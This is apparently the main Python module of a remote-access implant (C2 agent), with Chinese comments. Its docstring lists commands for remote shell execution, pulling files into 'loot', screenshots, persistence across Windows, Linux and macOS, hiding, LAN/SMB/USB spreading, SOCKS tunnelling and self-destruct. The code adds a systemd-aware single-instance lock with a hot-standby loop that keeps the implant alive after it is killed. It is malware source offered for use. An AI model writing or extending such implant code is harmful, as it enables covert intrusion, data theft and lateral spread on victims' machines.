"""植入体主体。

设计目标（取各家之长）
    * Sliver 的多传输：同一份代码跑 TCP / HTTP(S) / DNS / P2P
    * Havoc 的轻量信令：任务轮询而不是常驻大包
    * CS Beacon 的 sleep+jitter：避免固定心跳被流量分析
    * 自研：会话密钥每次握手重算，静态私钥永不落地在目标机

命令集（cmd 字段）
    help       打印全部命令与用法
    shell      执行系统命令，流式回传
    ps         进程列表
    ls         列目录
    cd         切换工作目录（服务端侧记录）
    cat        读文件
    upload     上传文件到目标
    download   下载目标文件到 loot
    rm         删除文件
    mkdir      建目录
    sysinfo    系统信息
    env        环境变量
    screenshot 截屏（有 PIL 则截，否则报错）
    sleep      调整心跳
    persist    安装持久化（run/run_hklm/startup/schtask/service/cron/systemd/launchagent）
    unpersist  清除全部持久化痕迹
    hide       迁移到隐藏目录 + 隐藏属性 + 重装持久化
    spread     LAN 存活扫描（lan）/ SMB 横向（smb）/ U 盘监控（usb）
    packinfo   查看自身加壳信息
    socks_open 开一条转发流（由 stream 消息驱动）
    selfdestruct 自毁（清持久化 + 删自身）
    kill       结束进程
"""

import base64
import io
import json
import os
import platform
import random
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time

from .. import __version__
from ..common.protocol import (Handshake, MSG_ERROR, MSG_PING,
                               MSG_POLL, MSG_PONG, MSG_REGISTER, MSG_REGISTER_ACK,
                               MSG_RELAY, MSG_RESULT, MSG_STREAM, MSG_TASK, FrameReader,
                               ProtocolError, derive_host_uid, derive_psk, envelope,
                               parse_envelope, session_id_for, session_id_for_host)
from ..common.protocol_v4 import prepare_client_handshake
from ..common.purecrypto import AEADError
from . import ops

from .runtime import CHUNK, READ_TIMEOUT, HELP_TEXT, _render_help, cfg_int  # noqa: F401

def main(cfg=None):
    if cfg is None:
        cfg = {}
    # 把 build_id 注入 ops：持久化台账与隐藏副本名都按 build 隔离。
    # 必须在任何 ops 调用之前完成，否则 already_resident() 会读到别的
    # build 的台账、误判「已驻留」而跳过 hide/persist（实测故障：
    # 第二个载荷上线后 systemd unit 仍指向上一版已删的副本，重启即失联）。
    try:
        ops.set_build_id(cfg.get("build_id", "") or "")
    except Exception:
        pass

    bid = cfg.get("build_id", "") or ""
    if os.environ.get("YJ_NO_LOCK") != "1":
        lock = _single_instance_lock(bid)
        if lock is None:
            # 锁冲突 = 同一台机器上已经有一份自己在跑。
            #
            # 这里的处理分两种情况，必须分开，否则两头都出问题：
            #
            # (1) 手动重复执行（操作员又跑了一遍样本、或一行命令被执行两次）
            #     直接返回。留一个待机进程纯属浪费，还会让操作员以为
            #     「命令卡住了」。
            #
            # (2) 由 systemd 拉起：不能直接返回。
            #     Restart=always 加锁冲突立刻 exit(0) 会形成重启风暴；
            #     换 Restart=on-failure 则进程一退出 unit 就变 inactive，
            #     systemd 不再看护，载荷被 kill 后没人拉起。
            #
            #     正确做法是原地待机当热备：systemd 眼里一直 active，
            #     每 15 秒试一次锁，主实例一死就地接管并重新握手。
            #     接管延迟最多 15 秒，且没有 fork/exec、不刷日志。
            if not _supervised():
                return
            while True:
                # 带抖动：万一有两个待机进程，不要锁步争抢
                time.sleep(12 + random.uniform(0, 6))
                lock = _single_instance_lock(bid)
                if lock is not None:
                    break
    Agent(cfg).run()


# ---- 兼容门面（1.0.7 拆分后保持 agent.<name> 导入不变）----
from .transports import Transport, TcpTransport, HttpTransport, DnsTransport  # noqa: E402,F401
from .executor import Executor  # noqa: E402,F401
from .identity import (_client_sid, _host_uid, _username, _primary_ip, _iter_pids,  # noqa: E402,F401
                       install_persistence, _single_instance_lock, _supervised)
from .agent_core import Agent  # noqa: E402,F401


if __name__ == "__main__":
    main(json.load(open(sys.argv[1])) if len(sys.argv) > 1 else {})
